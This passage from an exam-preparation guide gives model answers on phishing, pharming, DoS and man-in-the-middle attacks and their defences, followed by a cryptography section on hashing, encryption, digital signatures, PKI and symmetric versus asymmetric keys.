   - Angler phishing — fake customer-support accounts on social media that intercept complaints.

   Prevention methods

   Technical
   - Email filtering with SPF, DKIM and DMARC to block spoofed sender domains.
   - Multi-factor authentication — a stolen password alone becomes useless.
   - Web filtering and safe browsing to block known phishing URLs.
   - Anti-malware and endpoint protection on every machine.
   - HTTPS and certificate checking — verify the padlock and the actual domain name.

   Human
   - Regular awareness training and simulated phishing tests — the single most effective control, because phishing targets people, not systems.
   - Verify through a second channel — never act on an email request for payment or credentials without calling the requester on a known number.
   - Check the sender address and the link target carefully, not just the display text.
   - Never share OTP, PIN or password — no genuine bank ever asks for these.

   Organisational
   - Clear reporting procedure, incident response plan, and least-privilege access so a compromised account causes limited damage.

   How ARP poisoning works
   ![An ARP spoofing attack: the attacker sends forged ARP replies claiming the gateway's IP belongs to the attacker's MAC address, so the victim's traffic is sent to the attacker instead of the router](images/arp-spoofing-gfg.png)

   *ARP has no authentication — a host believes any ARP reply it receives. The attacker exploits that by broadcasting fake replies: "the router's IP is at **my** MAC". The victim updates its ARP cache, and from that moment every packet bound for the internet goes through the attacker first. Defences: **Dynamic ARP Inspection** with DHCP snooping, static ARP entries for critical hosts, port security, and encryption so that intercepted traffic is useless. (Diagram: GeeksforGeeks, "ARP Spoofing".)*

   What a phishing attack looks like
   ![A phishing attack: a fraudulent email or page imitating a trusted organisation tricks the user into handing over credentials or card details](images/phishing-gfg.webp)

   *Phishing is **social engineering, not a software flaw** — it attacks the person, not the system. Types: bulk **email phishing**; **spear phishing** aimed at one named individual; **whaling** aimed at executives; **smishing** by SMS and **vishing** by phone; **clone phishing**, a copy of a real message with the link swapped. Prevention: user training, SPF/DKIM/DMARC, link and attachment filtering, **MFA** (so a stolen password alone is useless), and a simple rule — never follow a link to log in, type the address yourself. (Diagram: GeeksforGeeks, "Phishing in Cyber Security".)*

2. **Briefly explain phishing attack and denial-of-service (DoS) attack.** *[BPSC (Ministry of Food) Network/Website Manager (CSE) 21.05.2025 compact it 1341 (ET: N/A)]*

Answer:

   Phishing attack
   - A social engineering attack in which the attacker impersonates a trusted organisation to trick the victim into revealing credentials, card details or OTP, or into installing malware.
   - Delivered by email, SMS (smishing), phone call (vishing) or social media.
   - Typical form: an email appearing to come from a bank saying "your account will be suspended — click here to verify", leading to a fake login page that captures the password.
   - Prevention: multi-factor authentication, email filtering with SPF/DKIM/DMARC, staff awareness training, verification through a second channel, and never sharing an OTP.

   Denial of Service (DoS) attack
   - An attack that makes a service unavailable to legitimate users by exhausting its bandwidth, CPU, memory or connection table.
   - Methods: SYN flood (half-open connections fill the table), UDP flood, ICMP flood, Ping of Death, and application-layer HTTP floods.
   - DDoS is the distributed form, launched from thousands of compromised machines forming a botnet, which makes it far harder to block.
   - Prevention: rate limiting, firewall and IPS filtering, DDoS scrubbing services, CDN, SYN cookies, and over-provisioned bandwidth.

   Key difference between them
   - Phishing targets the PERSON to steal information; DoS targets the SYSTEM to deny availability. Phishing breaches confidentiality, DoS breaches availability — two different corners of the CIA triad.

   Two very different attacks
   ![Phishing: a fake message imitating a trusted sender persuades the victim to reveal credentials](images/phishing-gfg.webp)

   ***Phishing** tricks a **person** into giving up credentials — it costs the attacker nothing and bypasses every technical control. **DoS** overwhelms a **system** so that genuine users cannot reach it. One targets trust, the other capacity. (Diagram: GeeksforGeeks, "Phishing in Cyber Security".)*

3. **(b) Distinguish between phishing and pharming. Give examples to explain.** *[BPSC Sub-Assistant Engineer (Ministry of Agriculture) 2021 compact it 801 (ET: N/A)]*

Answer: Both send the victim to a fake website to steal credentials, but they differ in HOW the victim gets there.

    | Point | Phishing | Pharming |
    |---|---|---|
    | Method | Tricks the user into clicking a malicious link | Redirects the user even when they type the correct address |
    | User action required | Yes — the victim must click something | No — the victim does nothing wrong |
    | Attack vector | Email, SMS, phone call, social media | DNS cache poisoning, compromised DNS server, altered hosts file |
    | Scale | One message reaches one inbox at a time | One poisoned DNS server redirects thousands of users at once |
    | URL in the address bar | Usually a slightly wrong domain, which a careful user may spot | The CORRECT domain, so nothing looks suspicious |
    | Detection by the user | Possible, by checking the link and sender | Almost impossible without checking the certificate |
    | Primary defence | Awareness, email filtering, MFA | DNSSEC, secure DNS, HTTPS certificate validation |
    | Danger level | Lower — depends on the user falling for it | Higher — the user cannot detect it by care alone |

    Examples

    Phishing
    - An email arrives appearing to come from a bank: "Your account will be suspended within 24 hours. Click here to verify." The link points to `www.dutch-bang1a.com` (with a digit "1" replacing the "l"). A careful user would notice the wrong domain.

    Pharming
    - The DNS resolver used by an office is poisoned. An employee correctly types `www.dutchbanglabank.com` in the browser, and the address bar shows exactly that — but the DNS answer points to the attacker's server, so a perfect replica of the login page appears. Nothing in the URL looks wrong.

    - Common defence for both: always check for HTTPS and a valid certificate. A pharming site cannot produce a certificate that a browser will accept for the real domain, so a certificate warning is the last line of defence.

   Phishing beside pharming
   ![A phishing attack using a fraudulent message to lure the victim to a fake site](images/phishing-gfg.webp)

   ***Phishing** needs the victim to **click** — a fake email with a link to a cloned bank site. **Pharming** needs no click at all: the attacker poisons DNS or the local hosts file, so typing the correct address still lands the victim on the fake site. Phishing attacks the user's judgement; pharming attacks the name resolution underneath. (Diagram: GeeksforGeeks, "Phishing in Cyber Security".)*

4. **Phishing attack এর মাধ্যমে কীভাবে attack করা হয়। উহার কারণে কি ক্ষতি হতে পারে?** *[NESCO Junior Assistant Manager (ICT) 2021 compact it 913 (ET: BUET)]*

Answer:

    (a) How a phishing attack is carried out
    - Step 1 — Preparation. The attacker registers a look-alike domain and builds a pixel-perfect copy of a real login page.
    - Step 2 — Bait. A message is sent by email, SMS or social media, impersonating a bank, employer or service provider, and creating urgency: "Your account will be blocked", "You have won a prize", "Verify immediately".
    - Step 3 — Hook. The victim clicks the link and reaches the fake page, or opens an attachment carrying malware.
    - Step 4 — Harvest. The victim enters username, password, card number or OTP, which goes straight to the attacker.
    - Step 5 — Exploit. The attacker logs into the real account, transfers money, or uses the credentials elsewhere because people reuse passwords.
    - Often the fake page then redirects to the genuine site, so the victim suspects nothing.

    (b) Damage it can cause

    To an individual
    - Direct financial loss from unauthorised transfers and card use.
    - Identity theft — loans and accounts opened in the victim's name.
    - Loss of personal data, photographs and private messages, sometimes leading to blackmail.
    - Account takeover of email, which then unlocks every other account through password reset.

    To an organisation
    - Large financial fraud, especially through Business Email Compromise where a finance officer is tricked into paying a fake invoice.
    - Data breach of customer records, with regulatory penalties.
    - Ransomware entry — most ransomware infections begin with a phishing email.
    - Reputational damage and loss of customer trust.
    - Operational disruption and incident response cost.
    - Legal liability under data protection rules.

    Prevention
    - Multi-factor authentication, staff awareness training with simulated phishing, email filtering with SPF/DKIM/DMARC, verifying any payment request through a second channel, and never sharing an OTP or PIN with anyone.

   Sitting in the middle
   ![A man-in-the-middle attack, where the attacker intercepts and may alter the traffic passing between two parties who believe they are talking directly to each other](images/mitm-attack-gfg.jpg)

   *In a MitM attack the attacker relays the conversation, so both sides believe the connection is direct. Entry routes: ARP spoofing on a LAN, a rogue Wi-Fi access point, DNS poisoning, or a fake certificate. Prevention: **end-to-end encryption (TLS)** with proper certificate validation and HSTS, avoiding open Wi-Fi or using a VPN over it, certificate pinning in apps, and DAI plus DHCP snooping on the switch. (Diagram: GeeksforGeeks, "Man in the Middle Attack".)*

   ফিশিং কীভাবে কাজ করে
   ![A phishing message impersonating a trusted organisation to steal the victim's credentials](images/phishing-gfg.webp)

   *আক্রমণকারী বিশ্বাসযোগ্য প্রতিষ্ঠানের (ব্যাংক, অফিস, কুরিয়ার) ছদ্মবেশে ইমেইল বা SMS পাঠায়, তাতে থাকে নকল ওয়েবসাইটের লিংক। ব্যবহারকারী সেখানে ইউজারনেম-পাসওয়ার্ড বা কার্ডের তথ্য দিলে তা সরাসরি আক্রমণকারীর কাছে চলে যায়। ক্ষতি — অ্যাকাউন্ট দখল, আর্থিক ক্ষতি, প্রতিষ্ঠানের নেটওয়ার্কে প্রবেশ (ransomware-এর প্রথম ধাপ প্রায়ই phishing), এবং সুনামহানি। (Diagram: GeeksforGeeks, "Phishing in Cyber Security".)*

## Cryptography (31)

1. **Explain the operational difference between Hashing and Encryption. [SO IT 25-07-2026]** *[DESCO Assistant Engineer (CSE) 10.09.2022 compact it 701 (ET: BUET)], [BKSP Assistant Programmer 03.12.2022 compact it 730 (ET: N/A)]*

Answer: The core difference is reversibility. Encryption is a TWO-WAY process designed to be undone; hashing is a ONE-WAY process designed never to be undone.

   | Point | Encryption | Hashing |
   |---|---|---|
   | Direction | Two-way — reversible with the key | One-way — cannot be reversed |
   | Key required | Yes, for both encryption and decryption | No key |
   | Output length | Same size as input or larger | Fixed length, regardless of input size |
   | Purpose | Confidentiality — keep data secret | Integrity — prove data has not changed |
   | Recovering the original | Possible with the correct key | Impossible; can only compare hashes |
   | Same input twice | May give different output (with a random IV) | Always gives the identical output |
   | Algorithms | AES, DES, 3DES, RSA, Blowfish | MD5, SHA-1, SHA-256, SHA-512, bcrypt |
   | Typical use | Encrypting a message, file or database column | Password storage, file integrity check, digital signature |

   Operational example
   - Encryption: `"Hello"` + key → `"X8#kL2p"` → decrypt with the key → `"Hello"` again.
   - Hashing: `"Hello"` → `185f8db32271fe25...` (64 hex characters for SHA-256). There is no way to get `"Hello"` back from that value.

   Why passwords are HASHED, not encrypted
   - If a password database is stolen, encrypted passwords can be decrypted once the key is found. Hashed passwords cannot be reversed at all.
   - Login works by hashing the entered password and comparing the two hashes — the system never needs to know the actual password.
   - A salt (a random value added before hashing) is used so that two users with the same password get different hashes, defeating rainbow tables.

   Hashing is not encryption
   ![A hash function taking an input of any length and producing a fixed-length digest, with no way to run the process backwards](images/hash-function-gfg.webp)

   ***Encryption is two-way** — it exists so that the data can be recovered, with a key. **Hashing is one-way** — it produces a fixed-length digest and is designed so that the input cannot be recovered at all. That is why passwords are hashed (nobody, including the bank, needs to read them back) and why messages are encrypted (the recipient must read them). A hash also detects tampering: change one bit of input and the whole digest changes. (Diagram: GeeksforGeeks, "Hash Functions".)*

2. **Explain the concepts of encryption and decryption with an example.** *[Combined Bank Officer (IT) 09.05.2026 debug it (ET: N/A)]*

Answer:
   - Encryption converts readable data (plaintext) into an unreadable form (ciphertext) using an algorithm and a key.
   - Decryption reverses that process, converting ciphertext back to plaintext with the correct key.

   ```
   Plaintext  --[Encryption algorithm + Key]-->  Ciphertext
   Ciphertext --[Decryption algorithm + Key]-->  Plaintext
   ```

   Simple example — Caesar cipher with a shift of 3
   - Plaintext: `HELLO`
   - Encryption: each letter moves 3 places forward → `KHOOR`
   - Anyone intercepting sees only `KHOOR`, which is meaningless.
   - Decryption: each letter moves 3 places back → `HELLO`

   Real-world example — online banking
   - The customer types their password on the bank's HTTPS page.
   - The browser encrypts it with a session key before it leaves the machine.
   - It travels the internet as ciphertext, so anyone sniffing the network sees only random bytes.
   - The bank's server decrypts it with the same session key and verifies it.

   Two types
   - Symmetric — one key both encrypts and decrypts. Fast, used for bulk data. AES, DES.
   - Asymmetric — a public key encrypts and a private key decrypts. Slower, but solves key distribution. RSA, ECC.
   - HTTPS uses both: asymmetric encryption to exchange a session key, then symmetric encryption for the actual data.

3. **What is social engineering? What is hashing? How is it different from encryption?** *[Combined Bank Officer (IT) 03.01.2026 debug it (ET: N/A)]*

Answer:

   (a) Social engineering
   - The art of manipulating PEOPLE into revealing confidential information or performing actions that compromise security. It attacks human psychology rather than technology.
   - Techniques: phishing, vishing (phone), smishing (SMS), pretexting (inventing a scenario), baiting (a malware-loaded USB left in a car park), tailgating (following someone through a secure door), and quid pro quo.
   - It exploits trust, fear, urgency, authority and curiosity.
   - Defence: awareness training, verification through a second channel, strict procedures for payment and credential requests, and multi-factor authentication.

   (b) Hashing
   - A one-way mathematical function that converts input of any size into a fixed-length string called a hash or digest.
   - Properties: deterministic (same input always gives the same hash), fast to compute, infeasible to reverse, collision resistant, and exhibiting the avalanche effect (a one-bit change in input completely changes the output).
   - Algorithms: MD5 (128-bit, broken), SHA-1 (160-bit, deprecated), SHA-256 and SHA-512 (secure), bcrypt and Argon2 (designed for passwords).
   - Uses: password storage, file integrity verification, digital signatures, blockchain.

   (c) Difference from encryption

   | Point | Hashing | Encryption |
   |---|---|---|
   | Reversible | No | Yes, with the key |
   | Key needed | No | Yes |
   | Output size | Fixed | Varies with input |
   | Goal | Integrity | Confidentiality |
   | Example use | Storing a password | Sending a secret message |

   What a hash does
   ![A hash function producing a fixed-length digest from an input of any size](images/hash-function-gfg.webp)

   ***Social engineering** is manipulating people rather than machines — phishing, pretexting, baiting, tailgating. **Hashing** turns data of any size into a fixed-length digest by a one-way function. It differs from encryption in that there is **no key and no way back**: you can only hash a fresh input and compare the two digests. (Diagram: GeeksforGeeks, "Hash Functions".)*

4. **What is Encryption? What are the types? Explain the role of Encryption in security.** *[Senior Officer IT (Job ID: 10225) Date: 22-05-2026 (ET: N/A)]*

Answer:

   (a) Encryption
   - The process of converting plaintext into ciphertext using an algorithm and a key, so that only someone with the correct key can read it.

   (b) Types

   By key structure
   - Symmetric encryption — one shared secret key for both encryption and decryption. Fast, ideal for bulk data. Examples: AES, DES, 3DES, Blowfish. Problem: securely distributing the key.
   - Asymmetric encryption — a public key encrypts and a private key decrypts. Solves key distribution and enables digital signatures. Slow, so it is used only on small data. Examples: RSA, ECC, Diffie-Hellman.

   By data state
   - Encryption at rest — stored data: full-disk encryption, database column encryption.
   - Encryption in transit — data moving over a network: TLS/HTTPS, VPN.
   - End-to-end encryption — only the two endpoints can read it; even the service provider cannot. WhatsApp, Signal.

   By operation
   - Block cipher — encrypts fixed-size blocks (AES uses 128-bit blocks).
   - Stream cipher — encrypts one bit or byte at a time (RC4, ChaCha20).

   (c) Role of encryption in security
   - Confidentiality — the primary role. Intercepted data is unreadable.
   - Integrity — combined with hashing (as in AES-GCM), it detects tampering.
   - Authentication — digital certificates prove a server's identity in HTTPS.
   - Non-repudiation — a digital signature proves who sent a message and prevents them denying it.
   - Regulatory compliance — PCI DSS, GDPR and the Bangladesh Bank ICT Security Guideline all mandate encryption of sensitive data.
   - Safe communication over untrusted networks — makes public Wi-Fi and the open internet usable for banking.
   - Protection after a breach — encrypted stolen data is worthless to the attacker.

   - Limitation to state: encryption protects DATA, not the endpoints. Weak key management, stolen keys and compromised devices defeat it entirely.

5. **Write the differences among encryption, hashing, and digital signatures. Mention their uses in cybersecurity.** *[NPCBL Sub Assistant Engineer: Cyber Security Analyst Date: 11 July 2026 (ET: N/A)]*

Answer:

   | Point | Encryption | Hashing | Digital Signature |
   |---|---|---|---|
   | Direction | Two-way, reversible | One-way, irreversible | One-way verification |
   | Key used | Symmetric or asymmetric key | No key | Sender's PRIVATE key to sign, PUBLIC key to verify |
   | Output | Ciphertext, size varies | Fixed-length digest | A signature block attached to the message |
   | Main goal | Confidentiality | Integrity | Authentication, integrity and non-repudiation |
   | Can the original be recovered | Yes, with the key | Never | Not applicable — the message travels alongside |
   | Algorithms | AES, RSA, 3DES | SHA-256, MD5, bcrypt | RSA, DSA, ECDSA |

   How a digital signature COMBINES the other two
   - The sender hashes the message → gets a digest.
   - The sender encrypts that digest with their PRIVATE key → this is the signature.
   - The receiver decrypts the signature with the sender's PUBLIC key → recovers the digest.
   - The receiver independently hashes the received message and compares the two digests.
   - If they match, the message is unaltered (integrity) and it genuinely came from the holder of the private key (authentication and non-repudiation).

   Uses in cybersecurity

   Encryption
   - HTTPS/TLS for web traffic, VPN tunnels, full-disk encryption, encrypted databases, end-to-end messaging.

   Hashing
   - Password storage (with salt), file integrity checking and malware detection, blockchain block linking, HMAC for message authentication, digital forensics evidence integrity.

   Digital signatures
   - SSL/TLS certificates, signed software updates (so malware cannot masquerade as an update), e-tendering and e-GP documents, legally binding electronic contracts, and blockchain transactions.

   Three different tools
   ![A hash function reducing any input to a fixed-size digest](images/hash-function-gfg.webp)

   ***Encryption** — reversible with a key, protects **confidentiality**. **Hashing** — irreversible, protects **integrity** and stores passwords. **Digital signature** — a hash of the message encrypted with the sender's private key; provides **authentication, integrity and non-repudiation** together. In banking: encryption secures the channel and stored card data, hashing stores PINs and verifies files, signatures authorise transactions and sign documents. (Diagram: GeeksforGeeks, "Hash Functions".)*

   ![A digital signature being created by hashing the message and encrypting the hash with the sender's private key, then verified by the receiver with the sender's public key](images/digital-signature-gfg.webp)

   *Note the order in a signature: **hash first, then encrypt the hash** — signing the whole message with a slow asymmetric algorithm would be impractical. (Diagram: GeeksforGeeks, "Digital Signatures".)*

6. **How many bits MD5 encryption?** *[BARI Assistant Maintenance Engineer 15.11.2025 compact it 1451 (ET: N/A)]*


Answer: **MD5 produces a 128-bit hash value (16 bytes)**, usually written as **32 hexadecimal characters**.

   First, a correction of terms
   - MD5 is a **hash function**, not encryption. Encryption is **two-way** — what is encrypted can be decrypted with the key. Hashing is **one-way**: there is no key and no way back.
   - MD5 stands for **Message Digest algorithm 5**, designed by Ron Rivest in 1991.

   What a hash function does
   - It takes an input of **any length** and produces an output of **fixed length** — always 128 bits for MD5, whether the input is one letter or a one-gigabyte file.
   - Properties a good hash must have:
     - **One-way** — the input cannot be recovered from the digest.
     - **Deterministic** — the same input always gives the same digest.
     - **Avalanche effect** — changing one bit of the input changes about half the output bits.
     - **Collision resistant** — it should be infeasible to find two inputs with the same digest.
   ```
   MD5("hello")  = 5d41402abc4b2a76b9719d911017c592
   MD5("Hello")  = 8b1a9953c4611296a827abf8c47804d7
                   ^ one capital letter changed - the whole digest is different
   ```

   Comparison of hash sizes

| Algorithm | Output size | Hex characters | Status |
|---|---|---|---|
| **MD5** | **128 bits** | 32 | **Broken** — collisions found in 2004 |
| SHA-1 | 160 bits | 40 | Deprecated — a real collision was demonstrated in 2017 |
| SHA-256 | 256 bits | 64 | Secure, the current default |
| SHA-512 | 512 bits | 128 | Secure |
| bcrypt / Argon2 | variable | — | Designed specifically for passwords (deliberately slow) |

   Why MD5 must not be used for security
   - A **collision** means two different inputs with the same digest. For MD5 these can now be produced in seconds on an ordinary computer, which destroys its value for signatures and certificates: a signature on a safe document would also be valid on a malicious one.
   - MD5 is also far too **fast** for password storage — a GPU can test billions of guesses per second. Passwords need a deliberately slow algorithm such as **bcrypt** or **Argon2**, with a **salt**.

   Where MD5 is still acceptable
   - Non-security uses only: a checksum to detect **accidental** file corruption after a download or a copy.

   Points to note
   - The number asked for is **128 bits**. Add "and MD5 is hashing, not encryption" — that single sentence usually earns the extra mark.

7. **What type of key used for decrypt message of PKI?** *[BARI Assistant Maintenance Engineer 10.05.2024 compact it 1462 (ET: N/A)]*


Answer: In PKI, a message is decrypted with the **receiver's PRIVATE key**.

   How the key pair works
   - Each party holds a mathematically linked **pair** of keys: a **public key** published to everyone, and a **private key** that never leaves its owner.
   - Whatever one key locks, **only the other key of the same pair can unlock**. Knowing the public key does not let anyone compute the private key.
   - So the sender encrypts with the **receiver's public key**, and only the receiver — the one holding the matching private key — can open it.

| Operation | Key used | Whose key | What it gives |
|---|---|---|---|
| **Encrypt a message** | public key | the **receiver's** | confidentiality |
| **Decrypt a message** | **private key** | the **receiver's** | confidentiality |
| **Create a digital signature** | private key | the **sender's** | authentication, non-repudiation |
| **Verify a digital signature** | public key | the **sender's** | authentication, integrity |

   The reversal that trips most students
   ```
   ENCRYPTION  uses the RECEIVER'S keys   (public to lock, private to unlock)
   SIGNING     uses the SENDER'S keys     (private to sign, public to verify)
   ```
   - The logic is simple once stated: for secrecy only the receiver may open it, so the receiver's private key must be needed. For proof of origin only the sender could have made it, so the sender's private key must be used.

   The components of PKI

| Component | Role |
|---|---|
| **Certificate Authority (CA)** | the trusted third party that issues and signs digital certificates |
| **Registration Authority (RA)** | verifies the applicant's identity before the CA issues a certificate |
| **Digital certificate (X.509)** | binds a public key to a verified identity; contains the subject, the public key, the validity dates and the CA's signature |
| **Certificate Revocation List (CRL) / OCSP** | the list of certificates cancelled before their expiry date |
| **Key repository** | the directory where public keys and certificates are published |

   Why the CA is necessary
   - Without it, an attacker could simply publish their own public key under your name. The certificate, signed by a CA the receiver already trusts, is what proves a public key really belongs to who it claims to.

   Points to note
   - In practice the public key is **not** used on the whole message. It encrypts a short random **session key**, and that session key encrypts the data with a fast symmetric cipher such as AES. This is **hybrid cryptography**, and it is how TLS works.

   Which key opens it
   ![Public key infrastructure encryption, where the public key encrypts and the matching private key decrypts](images/public-key-encryption-gfg.jpg)

   *In PKI a message is decrypted with the **recipient's private key** — the one key that never leaves its owner. The public key, distributed inside a certificate signed by a CA, is only ever used to encrypt or to verify a signature. (Diagram: GeeksforGeeks, "Public Key Encryption".)*

8. **6.2 Explain the operational difference between Hashing and Encryption.** *[Bangladesh Bank Senior Officer (IT), Grade-9 (Job ID-25104) 2024 (ET: N/A)]*

Answer: Operationally, encryption is designed to be UNDONE and hashing is designed never to be undone.

   | Aspect | Encryption | Hashing |
   |---|---|---|
   | Operation | Plaintext → ciphertext → plaintext | Input → digest, and stops there |
   | Reversibility | Reversible with the correct key | Mathematically irreversible |
   | Key | Required | None |
   | Output size | Proportional to input | Always fixed (SHA-256 → 256 bits, whatever the input) |
   | Determinism | Same input may give different ciphertext, if a random IV is used | Same input always gives the identical digest |
   | Security goal | Confidentiality | Integrity |
   | Verification method | Decrypt and read | Re-hash and compare digests |

   Operational example — how each is used at a bank
   - Encryption: a customer's account number stored in the database is encrypted. When the application needs it, it decrypts it with the key and displays it. The original value must be recoverable.
   - Hashing: the customer's login password is hashed with a salt. When they log in, the entered password is hashed the same way and the digests are compared. The bank never stores or recovers the actual password — even a full database theft does not reveal it.

   - The design rule that follows: if you need the original value back, encrypt. If you only ever need to CHECK a value, hash.

   The operational difference
   ![A hash function mapping any input to a fixed-size output that cannot be reversed](images/hash-function-gfg.webp)

   *Three practical differences: **reversibility** (encryption yes, hashing no), **output length** (encryption grows with the input, a hash is always the same size), and **purpose** (encryption protects confidentiality, hashing protects integrity and stores passwords). (Diagram: GeeksforGeeks, "Hash Functions".)*

9. **Breifly Explain Asymmetric encryption.** *[WZPGCL Assistant Engineer (CSE) 27.05.2023 compact it 501 (ET: N/A)]*

Answer: Asymmetric encryption, also called public key cryptography, uses a MATHEMATICALLY LINKED PAIR of keys — a public key that anyone may hold, and a private key kept secret by the owner.

   The rule
   - Whatever one key encrypts, only the OTHER key can decrypt.
   - Encrypt with the receiver's public key → only the receiver's private key can open it. This gives confidentiality.
   - Encrypt (sign) with the sender's private key → anyone can verify it with the sender's public key. This gives authentication.

   ![Asymmetric encryption: the sender encrypts the plaintext with the receiver's public key, and only the receiver's matching private key can turn the ciphertext back into plaintext](images/public-key-encryption-gfg.jpg)

   *The two keys are a mathematically linked pair. The public key may be published to the whole world; only the private key, which never leaves its owner, can undo what the public key did. (Diagram: GeeksforGeeks, "Public Key Encryption".)*

   Advantages
   - Solves the key distribution problem — no secret needs to be shared in advance.
   - Enables digital signatures and non-repudiation.
   - Scales well: `n` users need only `n` key pairs, whereas symmetric encryption needs `n(n−1)/2` shared keys.

   Disadvantages
   - Far slower than symmetric encryption — roughly 100 to 1000 times slower.
   - Requires a PKI with a trusted Certificate Authority to bind keys to identities.
   - Larger key sizes: RSA needs 2048 bits for the security AES gets from 128.

   Algorithms and uses
   - RSA (based on the difficulty of factoring large primes), ECC (elliptic curves, same security with much smaller keys), Diffie-Hellman (key exchange only), DSA/ECDSA (signatures only).
   - Used in HTTPS/TLS, SSH, PGP email, digital certificates, code signing and blockchain.
   - In practice it is combined with symmetric encryption: RSA or ECDH exchanges an AES session key, then AES encrypts the actual data. This gets the security of asymmetric with the speed of symmetric.

10. **Distinguish between Symmetric Encryption and Asymmetric Encryption. Give some examples of encryption algorithm. What are the different types of ciphers in cryptography? What are the factors to be considered for cryptographic strength?** *[Rupali Bank Ltd. Assistant Network Engineer 04.11.2023 compact it 533 (ET: MIST)]*

Answer:

    (a) Symmetric vs Asymmetric

    | Point | Symmetric | Asymmetric |
    |---|---|---|
    | Keys | ONE shared secret key | A PAIR — public and private |
    | Encrypt / decrypt | Same key for both | Public encrypts, private decrypts |
    | Speed | Very fast | 100-1000 times slower |
    | Key distribution | Difficult — the secret must be shared safely | Easy — the public key is published |
    | Number of keys for n users | `n(n−1)/2` | `2n` |
    | Key length for equivalent security | 128-256 bits | 2048-4096 bits (RSA) |
    | Digital signature support | No | Yes |
    | Best for | Bulk data encryption | Key exchange, signatures, small data |
    | Examples | AES, DES, 3DES, Blowfish, RC4 | RSA, ECC, Diffie-Hellman, DSA, ElGamal |

    (b) Example algorithms
    - Symmetric: AES (128/192/256-bit, the current standard), DES (56-bit, broken), 3DES (deprecated), Blowfish, Twofish, ChaCha20.
    - Hash (no key): SHA-256, SHA-512, MD5, bcrypt, Argon2.

    (c) Types of cipher

    By technique
    - Substitution cipher — each element is replaced by another. Caesar, Vigenère, monoalphabetic.
    - Transposition cipher — elements are rearranged, not replaced. Rail fence, columnar transposition.
    - Product cipher — combines both, which is what modern block ciphers do.

    By unit of operation
    - Block cipher — encrypts fixed-size blocks (AES: 128-bit blocks). Modes: ECB, CBC, CTR, GCM.
    - Stream cipher — encrypts one bit or byte at a time (RC4, ChaCha20). Faster, used where data arrives continuously.

    Classical vs modern
    - Classical ciphers (Caesar, Playfair, Hill, Vigenère) are all broken by frequency analysis; modern ones (AES, RSA, ECC) rely on computational hardness instead.

    (d) Factors affecting cryptographic strength
    - Key length — the most important factor; each extra bit doubles brute-force effort (AES-128 needs 2¹²⁸ attempts).
    - Algorithm strength, randomness & implementation quality — use a peer-reviewed standard algorithm with keys/IVs from a cryptographically secure random source (an IV must never repeat with the same key), resistant to side-channel, differential/linear cryptanalysis and birthday attacks.
    - Key management — generation, storage, rotation, destruction; most real breaches come from stolen keys, not broken maths.
    - Mode of operation — ECB leaks patterns and must be avoided; GCM gives confidentiality and integrity together.
    - Password hashing — salting plus a slow function (bcrypt, Argon2) to resist brute force.
    - Future-proofing — quantum resistance, since Shor's algorithm threatens RSA and ECC.

   The two key systems
   ![Symmetric key encryption using one shared secret key for both encryption and decryption, beside asymmetric encryption using a public key to encrypt and a matching private key to decrypt](images/symmetric-vs-asymmetric-gfg.webp)

   ***Symmetric** — one key encrypts and decrypts. Fast, suitable for bulk data, but the key must somehow be delivered securely, and *n* users need *n(n−1)/2* keys. Examples: **AES, DES, 3DES, Blowfish, RC4**. **Asymmetric** — a public key encrypts and only the matching private key decrypts. Solves key distribution and enables digital signatures, but is far slower. Examples: **RSA, Diffie–Hellman, ECC, DSA**. Real systems use both: asymmetric to agree a session key, symmetric to carry the data. (Diagram: GeeksforGeeks, "Symmetric and Asymmetric Key Encryption".)*

11. **What is Symmetric and Asymmetric Encryption? Explain with example.** *[NPCBL Executive Trainee (Software) 26.05.2023 compact it 499 (ET: IBA)]*

Answer:

    Symmetric encryption
    - Uses ONE shared secret key for both encryption and decryption. Both parties must already have the same key.
    - Fast and efficient, so it is used for bulk data.
    - Examples: AES, DES, 3DES, Blowfish.

    Example
    - Alice and Bob agree on the secret key `K = 7` in advance.
    - Alice encrypts `HELLO` by shifting each letter 7 places → `OLSSV`, and sends it.
    - Bob decrypts by shifting back 7 → `HELLO`.
    - Problem: how did they agree on `K = 7` safely in the first place? This is the key distribution problem.

    Asymmetric encryption
    - Uses a PAIR of mathematically linked keys — a public key that is published, and a private key kept secret.
    - What one key encrypts, only the other can decrypt.
    - Slow, so it is used for small data and key exchange.
    - Examples: RSA, ECC, Diffie-Hellman.

    Example
    - Bob publishes his public key openly. He keeps his private key secret.
    - Alice encrypts her message with Bob's public key and sends it.
    - Only Bob's private key can decrypt it — not even Alice can decrypt it once sent.
    - No secret had to be shared beforehand, which solves the key distribution problem.

    How they work together in practice — HTTPS
    - The browser and server use asymmetric encryption (RSA or ECDH) to agree on a random session key.
    - Then all page data is encrypted with symmetric AES using that session key.
    - This gives the key-distribution advantage of asymmetric encryption with the speed of symmetric encryption.

   One key or two
   ![Symmetric encryption with a single shared key, contrasted with asymmetric encryption using a public and private key pair](images/symmetric-vs-asymmetric-gfg.webp)

   *Symmetric, by analogy, is one key that both locks and unlocks the door — everyone who needs in must be given a copy, and that copy can be stolen in transit. Asymmetric is an open padlock anyone may use to lock a box, while only the owner holds the key that opens it. (Diagram: GeeksforGeeks, "Symmetric and Asymmetric Key Encryption".)*

12. **What is symmetric and Asymmetric key explain with example?** *[Mongla Port Authority Assistant Programmer 2023 compact it 573 (ET: N/A)]*

Answer:

    Symmetric key
    - A single secret key shared by both parties, used for both encryption and decryption.
    - Analogy: a door lock where both people have identical copies of the same key.
    - Example: a ZIP file protected with the password `bank123`. Anyone with that same password can open it. AES and DES work this way.

    Asymmetric key
    - A pair of keys — a public key distributed openly, and a private key kept secret by the owner.
    - Analogy: a letterbox. Anyone can drop a letter in through the public slot, but only the owner's key opens it to take letters out.
    - Example: Bob publishes his public key on his website. Anyone can encrypt a message to him with it, but only Bob's private key can decrypt it. RSA and ECC work this way.

    | Point | Symmetric key | Asymmetric key |
    |---|---|---|
    | Number of keys | One, shared | Two, a linked pair |
    | Speed | Fast | Slow |
    | Key sharing | Must be shared secretly | Public key is shared openly |
    | Keys for 100 users | 4,950 | 200 |
    | Digital signatures | Not possible | Possible |
    | Algorithms | AES, DES, 3DES, Blowfish | RSA, ECC, Diffie-Hellman |

   Key pairs explained
   ![A single shared key in symmetric encryption against the public/private key pair of asymmetric encryption](images/symmetric-vs-asymmetric-gfg.webp)

   *Worth remembering which way round the keys go: to send a **secret**, encrypt with the recipient's **public** key — only their private key opens it. To prove **who sent it**, encrypt (sign) with your own **private** key — anyone can verify with your public key. Secrecy and signing use the pair in opposite directions. (Diagram: GeeksforGeeks, "Symmetric and Asymmetric Key Encryption".)*

